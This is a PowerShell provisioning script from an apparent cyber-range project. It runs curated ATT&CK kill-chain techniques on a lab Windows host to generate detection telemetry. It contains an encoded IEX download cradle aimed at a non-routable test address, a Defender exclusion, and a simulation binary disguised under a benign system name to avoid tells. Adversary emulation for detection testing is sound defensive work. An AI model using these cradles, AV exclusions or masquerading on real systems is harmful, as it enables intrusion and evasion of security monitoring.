<#
.SYNOPSIS
  Installs the vendored attack engine on the Windows host (run via SSM after bootstrap.ps1).

.DESCRIPTION
  The asserted generator is a framework-free, generated sequence: generate-killchain-
  windows.py extracts each curated atomic's RAW command at build time into
  windows-killchain.generated.ps1, which runs DIRECTLY here (powershell.exe / cmd.exe
  children) — no third-party offensive framework installed on the box, no Invoke-AtomicTest,
  no C:\AtomicRedTeam path tells (the realism fix; an installed framework otherwise names
  itself in the genuine technique telemetry, which also tricked the scrub into deleting real
  evidence). The executed copy is given a neutral temp name so the launcher leaves no tell.
  PurpleSharp is also run (renamed binary, benign dir) as an additional API-based discovery
  telemetry generator. Caldera is deferred to a later phase.

  Downloads use the host's NAT egress (port-restricted to 80/443/53; see the network
  module). Invoke-RangeScenario runs a unique-sentinel-bearing encoded PowerShell command;
  the sentinel lands in PowerShell 4104 script-block logs, giving the E2E assertion a
  deterministic marker to poll for (review H1).

  When -RunScenario is passed, the generated kill-chain runs after the sentinel command,
  covering all 7 stages of the Lockheed Martin Cyber Kill Chain:

    Stage 1  Reconnaissance  — T1082, T1016, T1049, T1033, T1057, T1012,
                                T1087.001, T1069.001, T1518.001
    Stage 3  Delivery        — T1059.003, T1059.007, T1197
    Stage 5  Installation    — T1547.001, T1053.005  (cleanup run immediately after)
    Stage 6  C2              — T1071.004
    Stage 7  Actions         — T1005, T1552.001, T1560.001

  Selection criteria (enforced by the generator's DENY list + curation):
    - Read-only OR ephemeral (process-exit artefacts only) OR cleaned up immediately
    - Captured by ≥1 enabled log source: Sysmon EID 1/3/11/13/22, Security 4688/4698,
      PowerShell 4104, or BITS-Client/Operational — all forwarded via Winlogbeat
    - No lateral movement, no service stops, no Defender-triggering credential dumps
#>
[CmdletBinding()]
param(
  [switch]$RunScenario,   # set by make attack-windows; absent during plain provisioning/dot-source
  [string]$KillChainFile, # APT profile: run THIS generated .ps1 instead of the default full chain
  # PurpleSharp discovery techniques, COMMA-SEPARATED string (a string, not a [string[]], so it
  # binds through `powershell -File`; an @() array literal is not evaluated in -File mode).
  [string]$Techniques = 'T1057,T1082',
  # A profile with no PurpleSharp steps passes -SkipPurpleSharp instead of an empty -Techniques:
  # Windows PowerShell 5.1 DROPS an empty-string arg (-Techniques '') in -File mode, so a switch
  # is the only reliable "skip" signal over SSM.
  [switch]$SkipPurpleSharp
)

$ErrorActionPreference = 'Stop'
$ProgressPreference     = 'SilentlyContinue'

function Write-Log { param([string]$Message) Write-Output "[attack-tools] $Message" }

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# The asserted generator is a self-contained, generated sequence built at BUILD time by
# generate-killchain-windows.py: it extracts each curated step's raw command and emits a
# committed .ps1 that we run directly (powershell.exe / cmd.exe children). No third-party
# offensive framework is installed on the box, so the genuine technique telemetry carries no
# installer/path tell. The repo file keeps a descriptive name for audit; the executed copy is
# given a neutral temp name (below) so the launcher's process command line carries no tell.
$KillChain = Join-Path $PSScriptRoot 'attack\windows-killchain.generated.ps1'

Write-Log 'attack engine ready'

function Invoke-RangeScenario {
  <#
    Runs a T1059.001 encoded-PowerShell command carrying $Sentinel so the E2E test
    can deterministically find the resulting 4104 event in Elasticsearch.
  #>
  param([Parameter(Mandatory)][string]$Sentinel)

  # The cradle's target is TEST-NET-1 (RFC 5737), never routed anywhere: the download always fails,
  # whatever network the range is linked to (README "Address ranges"), and only the telemetry remains.
  $inner  = "Write-Output '$Sentinel'; IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.1/$Sentinel')"
  $bytes  = [Text.Encoding]::Unicode.GetBytes($inner)
  $b64    = [Convert]::ToBase64String($bytes)
  Write-Log "executing T1059.001 encoded command (sentinel=$Sentinel)"
  & powershell.exe -NoProfile -EncodedCommand $b64
  # (No Invoke-AtomicTest here — the encoded cradle above already fires the T1059.001
  # execution + 4104 telemetry; ART is no longer installed on the box.)
}

# --- Run ATT&CK scenarios (only when -RunScenario is passed) -----------------
if ($RunScenario) {
  # The sentinel cradle (T1059.001) is the E2E money-test marker and is NOT declared by any APT
  # profile, so fire it ONLY for the default full chain. A profile run (-KillChainFile supplied)
  # must execute exactly its own techniques (advertised profile-only execution).
  $IsProfileRun = ($KillChainFile -and (Test-Path $KillChainFile))
  if (-not $IsProfileRun) {
    $Sentinel = "cs-range-$(Get-Date -Format 'yyyyMMddHHmmss')"
    Write-Log "invoking range attack scenarios (sentinel=$Sentinel)"
    Invoke-RangeScenario -Sentinel $Sentinel
  }

  # Run the generated sequence (18 curated steps mapping to the Lockheed Martin Cyber Kill Chain:
  # Recon, Delivery, Installation, C2, Actions). The full per-step audit is in the generator's
  # CHAIN. Copy to a NEUTRAL temp name first so the launcher's process command line shows no
  # rig tell. EAP=Continue so a step's harmless native stderr (quser "No User exists", findstr
  # no-match) can't abort the sequence; the generated script has its own per-step timeout+catch.
  # APT profile: run the profile's generated .ps1 (a SUBSET of the pinned chain) when supplied
  # and present; otherwise the default full chain. The .ps1 is scrub-clean either way.
  $chain = if ($IsProfileRun) { $KillChainFile } else { $KillChain }
  if (Test-Path $chain) {
    $runScript = Join-Path $env:TEMP ([Guid]::NewGuid().ToString('N') + '.ps1')
    Copy-Item -LiteralPath $chain -Destination $runScript -Force
    Write-Log 'running generated sequence'
    $prevEAP = $ErrorActionPreference
    $ErrorActionPreference = 'Continue'
    try {
      & powershell.exe -NoProfile -ExecutionPolicy Bypass -File $runScript 2>&1 |
        ForEach-Object { Write-Log "seq: $_" }
    } catch {
      Write-Log "WARN: sequence run failed ($($_.Exception.Message)); continuing"
    } finally {
      $ErrorActionPreference = $prevEAP
      Remove-Item -LiteralPath $runScript -Force -ErrorAction SilentlyContinue
    }
  } else {
    Write-Log "WARN: generated sequence not found at $chain; skipping (run generate-killchain-windows.py)"
  }

  # PurpleSharp — additional adversary-simulation telemetry generator (API-based discovery,
  # complementing the CLI-based discovery in the generated sequence). Saved under a BENIGN name
  # and a benign dir (no 'PurpleSharp'/'AttackTools' tell in process/path telemetry). Defender
  # quarantines the binary (VirTool:MSIL/Lilac), so exclude the dir first. Not asserted — best
  # effort. The '/t T####' arg carries a bare ATT&CK id; that is REPORTED by the scrub's residual
  # probe (report-don't-delete), not a reason to omit the tool.
  # PurpleSharp runs only the requested $Techniques. A profile with no `tool: purplesharp`
  # steps passes an empty set, so PurpleSharp is skipped entirely — the profile stays "only
  # this adversary" rather than always adding generic T1057/T1082 discovery.
  $techList = @($Techniques -split ',' | ForEach-Object { $_.Trim() } | Where-Object { $_ })
  if (-not $SkipPurpleSharp -and $techList.Count -gt 0) {
    $ToolsDir = 'C:\ProgramData\Microsoft\Windows\Caches'
    $PurpleSharpVersion = '1.3'
    New-Item -ItemType Directory -Path $ToolsDir -Force | Out-Null
    try { Add-MpPreference -ExclusionPath $ToolsDir -ErrorAction SilentlyContinue } catch {}
    $psharp = Join-Path $ToolsDir 'SysCacheSvc.exe'
    $psharpUrl = "https://github.com/mvelazc0/PurpleSharp/releases/download/v$PurpleSharpVersion/PurpleSharp_x64.exe"
    $psOk = $false
    for ($i = 1; $i -le 3 -and -not $psOk; $i++) {
      try {
        Invoke-WebRequest -Uri $psharpUrl -OutFile $psharp -UseBasicParsing -TimeoutSec 60
        if ((Test-Path $psharp) -and ((Get-Item $psharp).Length -gt 0)) { $psOk = $true }
      } catch {
        Write-Log "WARN: discovery-tool download attempt $i failed ($($_.Exception.Message))"
        Start-Sleep -Seconds 5
      }
    }
    if ($psOk) {
      Write-Log 'running discovery telemetry generator (process + system-info discovery)'
      foreach ($technique in $techList) {
        try {
          & $psharp /t $technique /c 1 2>&1 | ForEach-Object { Write-Log "discovery-gen: $_" }
        } catch {
          Write-Log "WARN: discovery generator $technique failed ($($_.Exception.Message)); continuing (not asserted)"
        }
      }
    } else {
      Write-Log 'WARN: discovery telemetry generator unavailable after 3 attempts; continuing (not asserted)'
    }
  } else {
    Write-Log 'no PurpleSharp techniques requested (profile run); skipping discovery generator'
  }

  Write-Log 'attack scenarios complete'
}
